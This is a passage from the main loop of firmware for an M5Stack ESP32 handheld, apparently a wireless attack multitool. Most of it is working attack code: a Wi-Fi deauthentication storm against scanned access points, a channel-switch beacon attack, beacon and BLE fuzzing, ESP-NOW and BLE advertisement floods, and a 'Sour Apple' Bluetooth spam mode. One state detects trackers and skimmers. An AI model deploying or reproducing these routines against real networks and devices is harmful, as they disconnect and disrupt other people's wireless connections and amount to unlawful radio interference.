    }
    return;
  }

  if (appState == ST_DEAUTH_STORM) {
    if (M5.BtnB.pressedFor(800)) {
      stopDeauthStorm();
      appState = ST_MENU_RECON; menuSel = 16; drawMenu(true);
      return;
    }
    if ((millis() - lastStorm) >= 80) {
      lastStorm = millis();
      int idx = stormChIdx % scanCount;
      uint8_t ch = scanCh[idx] ? scanCh[idx] : 1;
      esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
      static uint16_t stormSeq = 0;
      static const uint8_t reasons[] = { 1, 7, 4 };
      memcpy(deauthFrame + 10, scanBssid[idx], 6);
      memcpy(deauthFrame + 16, scanBssid[idx], 6);
      for (int i = 0; i < 6; i++) {
        stormSeq++;
        deauthFrame[22] = (uint8_t)(stormSeq << 4);
        deauthFrame[23] = (uint8_t)(stormSeq >> 4);
        deauthFrame[24] = reasons[i % 3];
        deauthFrame[25] = 0x00;
        deauthFrame[0] = 0xC0;
        esp_wifi_80211_tx(WIFI_IF_AP, deauthFrame, sizeof(deauthFrame), false);
        deauthFrame[0] = 0xA0;
        esp_wifi_80211_tx(WIFI_IF_AP, deauthFrame, sizeof(deauthFrame), false);
        stormSent += 2;
      }
      stormChIdx++;
    }
    if ((millis() - lastTick) > 400) {
      lastTick = millis();
      drawStormScreen();
    }
    return;
  }

  if (appState == ST_CSA_ATTACK) {
    if (M5.BtnB.pressedFor(800)) {
      stopCsaAttack();
      appState = ST_MENU_RECON; menuSel = 17; drawMenu(true);
      return;
    }
    if (M5.BtnA.wasPressed() && scanCount > 1) {
      csaTarget = (csaTarget + 1) % scanCount;
      uint8_t origCh = scanCh[csaTarget] ? scanCh[csaTarget] : 1;
      csaNewChan = (origCh >= 11) ? 1 : origCh + 2;
      esp_wifi_set_channel(origCh, WIFI_SECOND_CHAN_NONE);
    }
    if ((millis() - lastCsa) >= 100) {
      lastCsa = millis();
      uint8_t origCh = scanCh[csaTarget] ? scanCh[csaTarget] : 1;
      int ln = buildCsaBeacon(scanSsid[csaTarget].c_str(), origCh, scanBssid[csaTarget], csaNewChan);
      for (int i = 0; i < 5; i++) {
        esp_wifi_80211_tx(WIFI_IF_AP, beaconBuf, ln, false);
        csaSent++;
      }
    }
    if ((millis() - lastTick) > 400) {
      lastTick = millis();
      drawCsaScreen();
    }
    return;
  }

  if (appState == ST_SSID_FUZZ) {
    if (M5.BtnB.pressedFor(800)) {
      stopSsidFuzz();
      appState = ST_MENU_RECON; menuSel = 18; drawMenu(true);
      return;
    }
    if ((millis() - lastFuzz) >= 100) {
      lastFuzz = millis();
      for (int i = 0; i < FUZZ_N; i++) {
        uint8_t bssid[6] = { 0x02, (uint8_t)random(256), (uint8_t)random(256),
                             (uint8_t)random(256), (uint8_t)random(256), (uint8_t)i };
        int plen = strlen(FUZZ_PATTERNS[i]);
        int ln = buildFuzzBeacon((const uint8_t*)FUZZ_PATTERNS[i], plen, reconChannel, bssid);
        esp_wifi_80211_tx(WIFI_IF_AP, beaconBuf, ln, false);
        fuzzSent++;
      }
    }
    if ((millis() - lastHop) > 200) {
      lastHop = millis();
      reconChannel = (reconChannel % 11) + 1;
      esp_wifi_set_channel(reconChannel, WIFI_SECOND_CHAN_NONE);
    }
    if ((millis() - lastTick) > 400) {
      lastTick = millis();
      drawFuzzScreen();
    }
    return;
  }

  if (appState == ST_ESPNOW_FLOOD) {
    if (M5.BtnB.pressedFor(800)) {
      stopEspnowFlood();
      appState = ST_MENU_RECON; menuSel = 19; drawMenu(true);
      return;
    }
    if ((millis() - lastEspnow) >= 20) {
      lastEspnow = millis();
      for (int i = 0; i < 10; i++) {
        for (int j = 0; j < (int)sizeof(espnowPayload); j++) espnowPayload[j] = (uint8_t)random(256);
        static const uint8_t bcast[6] = {0xFF,0xFF,0xFF,0xFF,0xFF,0xFF};
        esp_now_send(bcast, espnowPayload, sizeof(espnowPayload));
        espnowSent++;
      }
    }
    if ((millis() - lastHop) > 500) {
      lastHop = millis();
      reconChannel = (reconChannel % 13) + 1;
      esp_wifi_set_channel(reconChannel, WIFI_SECOND_CHAN_NONE);
    }
    if ((millis() - lastTick) > 400) {
      lastTick = millis();
      drawEspnowScreen();
    }
    return;
  }

  if (appState == ST_BLE_FLOOD) {
    if (M5.BtnB.pressedFor(800)) {
      stopBleFlood();
      appState = ST_MENU_RECON; menuSel = 20; drawMenu(true);
      return;
    }
    if ((millis() - lastBleFlood) >= 40) {
      lastBleFlood = millis();
      uint16_t company = (uint16_t)random(0xFFFF);
      uint8_t data[24];
      for (int i = 0; i < 24; i++) data[i] = (uint8_t)random(256);
      BLEAdvertisementData ad;
      ad.setFlags(BLEAdvFlag::GeneralDisc | BLEAdvFlag::BrEdrNotSupported);
      ad.setManufacturerData(company, data, 24);
      ad.setName("VEX" + String(random(10000)));
      BLEAdvertising adv = BLE.getAdvertising();
      adv.setAdvertisementData(ad);
      adv.start();
      delay(15);
      adv.stop();
      bleFloodSent++;
    }
    if ((millis() - lastTick) > 400) {
      lastTick = millis();
      drawBleFloodScreen();
    }
    return;
  }

  if (appState == ST_BLE_SOUR) {
    sourTick();
    if (M5.BtnA.wasPressed()) {
      sourMode = (sourMode + 1) % SOUR_MODE_COUNT;
      drawSourScreen();
    }
    if (M5.BtnB.pressedFor(800)) {
      stopSourApple();
      appState = ST_MENU_RECON; menuSel = 21; drawMenu(true);
      return;
    }
    if ((millis() - lastTick) > 400) {
      lastTick = millis();
      drawSourScreen();
    }
    return;
  }

  if (appState == ST_BLE_DETECT) {
    if (M5.BtnA.wasPressed() || M5.BtnB.pressedFor(800)) {
      stopBleDetect();
      appState = ST_MENU_RECON; menuSel = 22; drawMenu(true);
      return;
    }
    int threats = 0;
    for (int i = 0; i < bleCount; i++)
      if (bleDevices[i].tracker || bleDevices[i].kind == "Skimmer suspect" || bleDevices[i].kind == "Flipper")
        threats++;
    if (threats > detectLastThreats) {
      detectAlerts += (threats - detectLastThreats);
      if (soundOn) M5.Speaker.tone(2800, 300);
    }
    detectLastThreats = threats;
    if ((millis() - lastDetectRedraw) > 800) {
      lastDetectRedraw = millis();
      drawDetectScreen();
    }
    return;
  }

  if (appState == ST_BLE_FUZZ) {
    if (M5.BtnB.pressedFor(800)) {
      stopBleFuzz();
      appState = ST_MENU_RECON; menuSel = 23; drawMenu(true);
      return;
    }
    if ((millis() - lastBleFuzz) >= 80) {
      lastBleFuzz = millis();
      int pidx = (int)(bleFuzzSent % BLE_FUZZ_N);
      BLEAdvertisementData ad;
      if (pidx == 0) {
        // OverLongName: 30-char name to push BLE AD limits
        ad.setName("FUZZ_OVERFLOW_SSID_VERY_LONG!!");
        ad.setFlags(BLEAdvFlag::GeneralDisc | BLEAdvFlag::BrEdrNotSupported);
      } else if (pidx == 1) {
        // InvalidFlags
        uint8_t raw[3] = {0x02, 0x01, 0xFF};
        ad.addRaw(raw, 3);
      } else {
        // Manufacturer data with the fuzz pattern
        uint16_t company = (pidx % 2 == 0) ? 0x0000 : 0xFFFF;
        ad.setFlags(BLEAdvFlag::GeneralDisc | BLEAdvFlag::BrEdrNotSupported);
        ad.setManufacturerData(company, BLE_FUZZ_PATTERNS[pidx].data, BLE_FUZZ_PATTERNS[pidx].dataLen);
      }
      BLEAdvertising adv = BLE.getAdvertising();
      adv.setAdvertisementData(ad);
      adv.start();
      delay(30);
      adv.stop();
      bleFuzzSent++;
    }
    if ((millis() - lastTick) > 400) {
      lastTick = millis();
      drawBleFuzzScreen();
    }
    return;
  }

  if (appState == ST_IR_LEARN) { handleIrLearn(); return; }
  if (appState == ST_IR_PICK)  { handleIrPick();  return; }

  // Menu states (ST_MENU_MAIN / ST_MENU_PORTAL / ST_MENU_DUCK / ST_MENU_RECON / ST_MENU_IR / ST_MENU_CONFIG)
  handleMenuButtons();

  // Keep the header battery live without a full repaint. Guarded so it doesn't
  // run if a selection just left the menu.
  if ((millis() - lastTick) > TICK_TIMER) {
    lastTick = millis();
    drawBatteryAt(206, 6, TFT_WHITE, C_HDR_TOP);
    pulseSelection();   // breathing glow on the highlighted row
  }
}